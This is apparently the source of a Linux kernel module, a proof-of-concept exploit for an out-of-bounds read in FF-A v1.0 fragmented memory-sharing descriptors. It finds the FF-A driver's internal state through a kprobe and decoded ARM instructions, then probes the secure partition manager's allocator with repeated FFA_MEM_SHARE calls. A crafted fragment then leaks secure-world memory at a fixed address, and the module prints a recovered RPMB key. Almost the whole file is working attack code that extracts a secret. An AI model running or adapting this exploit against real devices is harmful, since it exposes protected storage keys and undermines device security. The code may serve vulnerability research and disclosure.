// Author: @mako233

#include <linux/arm-smccc.h>
#include <linux/build_bug.h>
#include <linux/init.h>
#include <linux/kprobes.h>
#include <linux/module.h>
#include <linux/mutex.h>
#include <linux/printk.h>
#include <linux/types.h>

#define FFA_ERROR                       0x84000060UL
#define FFA_SUCCESS                     0x84000061UL
#define FFA_VERSION                     0x84000063UL
#define FFA_RX_RELEASE                  0x84000065UL
#define FFA_ID_GET                      0x84000069UL
#define FFA_MEM_SHARE                   0x84000073UL
#define FFA_MEM_RECLAIM                 0x84000077UL
#define FFA_MEM_FRAG_RX                 0x8400007aUL
#define FFA_MEM_FRAG_TX                 0x8400007bUL

#define FFA_VERSION_1_0                 0x00010000UL
#define FFA_RET_INVALID_PARAMETERS      (-2L)
#define FFA_RET_NO_MEMORY               (-3L)

#define MAILBOX_SIZE                    0x1000U
#define V10_DESC_TOTAL_LEN               0x50U
#define V10_DESC_FIRST_FRAG_LEN          0x40U
#define V10_DESC_LAST_FRAG_LEN           0x10U
#define RX_SOURCE_DATA_OFFSET            0x30U

#define SPMC_DATASTORE_BASE              0x88894808ULL
#define SPMC_DATASTORE_SIZE              0x00080000ULL
#define SPMC_OBJECT_HEADER_SIZE          0x20ULL

#define RPMB_OPAD_RESIDUE_VA             0x88958068ULL

#define RPMB_KEY_SIZE                    32U
#define RPMB_OPAD_XOR                    0x5cU

struct ffa_drv_info_prefix {
	u32 version;
	u16 vm_id;
	u16 padding;
	struct mutex rx_lock;
	struct mutex tx_lock;
	void *rx_buffer;
	void *tx_buffer;
	size_t rxtx_bufsz;
};

typedef void (ffa_invoke_fn)(struct arm_smccc_1_2_regs,
			     struct arm_smccc_1_2_regs *);

static struct kprobe ffa_version_get_probe = {
	.symbol_name = "ffa_api_version_get",
};

static struct arm_smccc_1_2_regs request;
static struct arm_smccc_1_2_regs response;
static ffa_invoke_fn *invoke_ffa;
static u8 saved_rx[MAILBOX_SIZE];
static u8 saved_tx[MAILBOX_SIZE];
static u8 residue[RPMB_KEY_SIZE];
static u8 recovered_key[RPMB_KEY_SIZE];

static __always_inline unsigned long decode_adrp_target(unsigned long pc,
						 u32 insn)
{
	s64 imm;

	imm = ((s64)((insn >> 5) & 0x7ffff) << 2) |
	      ((insn >> 29) & 0x3);
	imm = sign_extend64(imm, 20) << 12;
	return (pc & PAGE_MASK) + imm;
}

static __always_inline struct ffa_drv_info_prefix *resolve_ffa_drv_info(void)
{
	ffa_invoke_fn **invoke_slot;
	struct ffa_drv_info_prefix **slot;
	struct ffa_drv_info_prefix *info;
	unsigned long fn;
	unsigned long page;
	u32 adrp;
	u32 ldr;
	u32 imm12;
	int rc;

	rc = register_kprobe(&ffa_version_get_probe);
	if (rc) {
		pr_notice("ffa_frag_poc: kprobe_resolve_failed rc=%d\n", rc);
		return NULL;
	}
	fn = (unsigned long)ffa_version_get_probe.addr;
	unregister_kprobe(&ffa_version_get_probe);

	adrp = READ_ONCE(*(u32 *)(fn + 4));
	ldr = READ_ONCE(*(u32 *)(fn + 8));
	if ((adrp & 0x9f000000U) != 0x90000000U ||
	    (ldr & 0xffc00000U) != 0xf9400000U) {
		pr_notice("ffa_frag_poc: drv_info_decode_failed fn=%px adrp=%#x ldr=%#x\n",
			  (void *)fn, adrp, ldr);
		return NULL;
	}

	page = decode_adrp_target(fn + 4, adrp);
	imm12 = (ldr >> 10) & 0xfff;
	slot = (struct ffa_drv_info_prefix **)(page + ((unsigned long)imm12 << 3));
	info = READ_ONCE(*slot);
	invoke_slot = (ffa_invoke_fn **)((u8 *)slot - sizeof(*invoke_slot));
	invoke_ffa = READ_ONCE(*invoke_slot);
	pr_notice("ffa_frag_poc: drv_info_fn=%px slot=%px info=%px invoke_slot=%px invoke=%px\n",
		  (void *)fn, slot, info, invoke_slot, invoke_ffa);
	return info;
}

static __always_inline void ffa_call(unsigned long fid,
				     unsigned long a1,
				     unsigned long a2,
				     unsigned long a3,
				     unsigned long a4)
{
	request.a0 = fid;
	request.a1 = a1;
	request.a2 = a2;
	request.a3 = a3;
	request.a4 = a4;
	request.a5 = 0;
	request.a6 = 0;
	request.a7 = 0;
	invoke_ffa(request, &response);
}

static __always_inline void zero_bytes(u8 *buf, size_t size)
{
	size_t i;

	for (i = 0; i < size; ++i)
		WRITE_ONCE(buf[i], 0);
}

static __always_inline void build_first_fragment(u8 *tx, u32 target_offset)
{
	zero_bytes(tx, MAILBOX_SIZE);

	/* FF-A v1.0 memory transaction descriptor. */
	*(u16 *)(tx + 0x00) = 0;              /* sender_id */
	*(u16 *)(tx + 0x02) = 0;              /* attributes */
	*(u32 *)(tx + 0x04) = 0;              /* flags; EL3 sets SHARE */
	*(u64 *)(tx + 0x08) = 0;              /* handle; EL3 overwrites */
	*(u32 *)(tx + 0x10) = 0;              /* tag low */
	*(u32 *)(tx + 0x14) = target_offset;  /* tag high -> confused offset */
	*(u32 *)(tx + 0x18) = 0;              /* v1.0 reserved */
	*(u32 *)(tx + 0x1c) = 1;              /* one EMAD */

	/* v1.0 EMAD starts at +0x20. First dword is confused as 0x10 offset. */
	*(u32 *)(tx + 0x20) = 0x10;
	*(u32 *)(tx + 0x24) = 0x30;           /* composite offset */
	*(u64 *)(tx + 0x28) = 0;

	/* Composite header; the range itself is the missing final fragment. */
	*(u32 *)(tx + 0x30) = 1;              /* total page count */
	*(u32 *)(tx + 0x34) = 1;              /* address range count */
	*(u64 *)(tx + 0x38) = 0;
}

static __always_inline void build_invalid_final_fragment(u8 *tx)
{
	zero_bytes(tx, V10_DESC_LAST_FRAG_LEN);
	*(u64 *)(tx + 0x00) = 0;  /* deliberately invalid physical address */
	*(u32 *)(tx + 0x08) = 1;
	*(u32 *)(tx + 0x0c) = 0;
}

static __always_inline void build_allocator_probe(u8 *tx)
{
	zero_bytes(tx, MAILBOX_SIZE);
	*(u16 *)(tx + 0x00) = 0;
	*(u16 *)(tx + 0x02) = 0;
	*(u32 *)(tx + 0x04) = 0;
	*(u64 *)(tx + 0x08) = 0;
	*(u64 *)(tx + 0x10) = 0;
	*(u32 *)(tx + 0x18) = 0;
	*(u32 *)(tx + 0x1c) = 0; /* forces fill_desc to free and return -2 */
}

static __always_inline bool measure_datastore_allocated(u8 *tx,
						 u64 *allocated_out,
						 unsigned int *queries_out)
{
	unsigned int low_units = 0x40U >> 4;
	unsigned int high_units = 0x7ffe0U >> 4;
	unsigned int best_units = 0;
	unsigned int queries = 0;
	unsigned int mid_units;
	u32 desc_size;
	long error;

	while (low_units <= high_units) {
		mid_units = low_units + ((high_units - low_units) >> 1);
		desc_size = mid_units << 4;
		build_allocator_probe(tx);
		smp_wmb();
		ffa_call(FFA_MEM_SHARE, desc_size,
			 V10_DESC_FIRST_FRAG_LEN, 0, 0);
		++queries;
		error = response.a0 == FFA_ERROR ? (long)response.a2 : 0;
		pr_notice("ffa_frag_poc: allocator_query=%u desc_size=%#x a0=%#lx error=%ld\n",
			  queries, desc_size, response.a0, error);

		if (response.a0 == FFA_ERROR &&
		    error == FFA_RET_INVALID_PARAMETERS) {
			best_units = mid_units;
			low_units = mid_units + 1;
		} else if (response.a0 == FFA_ERROR &&
			   error == FFA_RET_NO_MEMORY) {
			if (mid_units == 0)
				break;
			high_units = mid_units - 1;
		} else {
			pr_notice("ffa_frag_poc: allocator_measurement_unexpected_stop\n");
			return false;
		}
	}

	if (best_units == 0)
		return false;

	*allocated_out = SPMC_DATASTORE_SIZE -
			 ((u64)best_units << 4) - SPMC_OBJECT_HEADER_SIZE;
	*queries_out = queries;
	return true;
}

static int __init ffa_v10_frag_oob_init(void)
{
	struct ffa_drv_info_prefix *info;
	u8 *rx;
	u8 *tx;
	unsigned long original_version;
	unsigned long negotiated_version;
	unsigned long id_get_a0;
	unsigned long id_get_a2;
	unsigned long share_a0;
	unsigned long share_a2;
	unsigned long handle_lo = 0;
	unsigned long handle_hi = 0;
	unsigned long frag_rx_a0 = 0;
	unsigned long frag_rx_a2 = 0;
	unsigned long frag_rx_a3 = 0;
	unsigned long rx_release_a0 = 0;
	unsigned long cleanup_a0 = 0;
	unsigned long cleanup_a2 = 0;
	u64 allocated_before;
	u64 object_base;
	u64 descriptor_base;
	u64 target_va;
	u64 target_delta;
	u32 target_offset;
	bool object_created = false;
	bool rx_owned = false;
	unsigned int allocator_queries;
	unsigned int i;

	BUILD_BUG_ON(offsetof(struct ffa_drv_info_prefix, rx_buffer) != 88);
	BUILD_BUG_ON(offsetof(struct ffa_drv_info_prefix, tx_buffer) != 96);
	BUILD_BUG_ON(offsetof(struct ffa_drv_info_prefix, rxtx_bufsz) != 104);

	info = resolve_ffa_drv_info();
	if (!info || !invoke_ffa || !info->rx_buffer || !info->tx_buffer ||
	    info->rxtx_bufsz != MAILBOX_SIZE || info->vm_id != 0 ||
	    (info->version & 0xffff0000U) != 0x00010000U) {
		pr_notice("ffa_frag_poc: driver_state_invalid info=%px\n", info);
		return 0;
	}

	original_version = info->version;
	pr_notice("ffa_frag_poc: driver_version=%#lx vm_id=%#x rx=%px tx=%px size=%zu\n",
		  original_version, info->vm_id, info->rx_buffer,
		  info->tx_buffer, info->rxtx_bufsz);
	pr_notice("ffa_frag_poc: datastore_base=%#llx datastore_size=%#llx key_va=%#llx\n",
		  SPMC_DATASTORE_BASE, SPMC_DATASTORE_SIZE, RPMB_OPAD_RESIDUE_VA);

	ffa_call(FFA_VERSION, FFA_VERSION_1_0, 0, 0, 0);
	negotiated_version = response.a0;
	ffa_call(FFA_ID_GET, 0, 0, 0, 0);
	id_get_a0 = response.a0;
	id_get_a2 = response.a2;
	pr_notice("ffa_frag_poc: protocol version_request=0x10000 version_response=%#lx id_get_a0=%#lx id_get_a2=%#lx\n",
		  negotiated_version, id_get_a0, id_get_a2);

	if ((negotiated_version & 0xffff0000UL) != 0x00010000UL ||
	    id_get_a0 != FFA_SUCCESS || (id_get_a2 & 0xffffUL) != info->vm_id) {
		ffa_call(FFA_VERSION, original_version, 0, 0, 0);
		pr_notice("ffa_frag_poc: protocol_check_failed restored_version_request=%#lx restore_response=%#lx\n",
			  original_version, response.a0);
		return 0;
	}

	rx = info->rx_buffer;
	tx = info->tx_buffer;

	mutex_lock(&info->tx_lock);
	mutex_lock(&info->rx_lock);
	for (i = 0; i < MAILBOX_SIZE; ++i) {
		saved_tx[i] = READ_ONCE(tx[i]);
		saved_rx[i] = READ_ONCE(rx[i]);
	}
	if (!measure_datastore_allocated(tx, &allocated_before,
					 &allocator_queries)) {
		pr_notice("ffa_frag_poc: verdict=ALLOCATOR_MEASUREMENT_FAILED_STOP_NO_SCAN\n");
		goto out_restore;
	}

	object_base = SPMC_DATASTORE_BASE + allocated_before;
	descriptor_base = object_base + SPMC_OBJECT_HEADER_SIZE;
	target_va = RPMB_OPAD_RESIDUE_VA;
	if (target_va <= descriptor_base ||
	    target_va - descriptor_base > 0xffffffffULL ||
	    ((target_va - descriptor_base) & 7ULL) != 0) {
		pr_notice("ffa_frag_poc: verdict=TARGET_OFFSET_INVALID_STOP_NO_SCAN allocated=%#llx descriptor=%#llx target=%#llx\n",
			  allocated_before, descriptor_base, target_va);
		goto out_restore;
	}
	target_delta = target_va - descriptor_base;
	target_offset = (u32)target_delta;
	pr_notice("ffa_frag_poc: allocator_queries=%u allocated=%#llx free=%#llx object=%#llx descriptor=%#llx target_offset=%#x\n",
		  allocator_queries, allocated_before,
		  SPMC_DATASTORE_SIZE - allocated_before,
		  object_base, descriptor_base, target_offset);

	build_first_fragment(tx, target_offset);
	zero_bytes(rx, MAILBOX_SIZE);
	smp_wmb();

	ffa_call(FFA_MEM_SHARE, V10_DESC_TOTAL_LEN,
		 V10_DESC_FIRST_FRAG_LEN, 0, 0);
	share_a0 = response.a0;
	share_a2 = response.a2;
	pr_notice("ffa_frag_poc: mem_share a0=%#lx a1=%#lx a2=%#lx a3=%#lx a4=%#lx target_offset=%#x\n",
		  response.a0, response.a1, response.a2,
		  response.a3, response.a4, target_offset);

	if (response.a0 != FFA_MEM_FRAG_RX ||
	    response.a3 != V10_DESC_FIRST_FRAG_LEN) {
		pr_notice("ffa_frag_poc: verdict=MEM_SHARE_LAYOUT_REJECTED error=%ld\n",
			  response.a0 == FFA_ERROR ? (long)share_a2 : 0L);
		goto out_restore;
	}

	handle_lo = response.a1;
	handle_hi = response.a2;
	object_created = true;

	ffa_call(FFA_MEM_FRAG_RX, handle_lo, handle_hi, 0, 0);
	frag_rx_a0 = response.a0;
	frag_rx_a2 = response.a2;
	frag_rx_a3 = response.a3;
	pr_notice("ffa_frag_poc: frag_rx a0=%#lx a1=%#lx a2=%#lx a3=%#lx a4=%#lx\n",
		  response.a0, response.a1, response.a2,
		  response.a3, response.a4);

	if (response.a0 != FFA_MEM_FRAG_TX) {
		pr_notice("ffa_frag_poc: verdict=FRAG_RX_REJECTED error=%ld\n",
			  response.a0 == FFA_ERROR ? (long)frag_rx_a2 : 0L);
		goto out_cleanup_object;
	}
	rx_owned = true;
	smp_rmb();

	for (i = 0; i < RPMB_KEY_SIZE; ++i) {
		residue[i] = READ_ONCE(rx[RX_SOURCE_DATA_OFFSET + i]);
		recovered_key[i] = residue[i] ^ RPMB_OPAD_XOR;
	}
	pr_notice("ffa_frag_poc: residue_source_va=%#llx residue=%*phN\n",
		  RPMB_OPAD_RESIDUE_VA, RPMB_KEY_SIZE, residue);
	pr_notice("ffa_frag_poc: recovered_rpmb_key=%*phN\n",
		  RPMB_KEY_SIZE, recovered_key);

out_cleanup_object:
	if (rx_owned) {
		ffa_call(FFA_RX_RELEASE, 0, 0, 0, 0);
		rx_release_a0 = response.a0;
		pr_notice("ffa_frag_poc: rx_release a0=%#lx a2=%#lx\n",
			  response.a0, response.a2);
		rx_owned = false;
	}

	if (object_created) {
		build_invalid_final_fragment(tx);
		smp_wmb();
		ffa_call(FFA_MEM_FRAG_TX, handle_lo, handle_hi,
			 V10_DESC_LAST_FRAG_LEN, 0);
		cleanup_a0 = response.a0;
		cleanup_a2 = response.a2;
		pr_notice("ffa_frag_poc: cleanup_frag_tx a0=%#lx a2=%#lx expected_error=-2\n",
			  cleanup_a0, cleanup_a2);

		if (cleanup_a0 == FFA_SUCCESS) {
			ffa_call(FFA_MEM_RECLAIM, handle_lo, handle_hi, 0, 0);
			pr_notice("ffa_frag_poc: cleanup_reclaim a0=%#lx a2=%#lx\n",
				  response.a0, response.a2);
		}
	}

out_restore:
	ffa_call(FFA_VERSION, original_version, 0, 0, 0);
	pr_notice("ffa_frag_poc: restore_version_request=%#lx restore_response=%#lx\n",
		  original_version, response.a0);

	for (i = 0; i < MAILBOX_SIZE; ++i) {
		WRITE_ONCE(tx[i], saved_tx[i]);
		WRITE_ONCE(rx[i], saved_rx[i]);
	}
	smp_wmb();
	mutex_unlock(&info->rx_lock);
	mutex_unlock(&info->tx_lock);

	zero_bytes(saved_tx, sizeof(saved_tx));
	zero_bytes(saved_rx, sizeof(saved_rx));
	zero_bytes(residue, sizeof(residue));
	zero_bytes(recovered_key, sizeof(recovered_key));
	pr_notice("ffa_frag_poc: completed fixed_target=%#llx scanned_offsets=0 scanned_handles=0 buffers_restored=1\n",
		  RPMB_OPAD_RESIDUE_VA);
	return 0;
}

static void __exit ffa_v10_frag_oob_exit(void)
{
	pr_info("ffa_frag_poc: unloaded\n");
}

module_init(ffa_v10_frag_oob_init);
module_exit(ffa_v10_frag_oob_exit);

MODULE_DESCRIPTION("Exact-address FF-A v1.0 fragmented descriptor OOB-read PoC");
MODULE_AUTHOR("mako233");
MODULE_LICENSE("GPL");
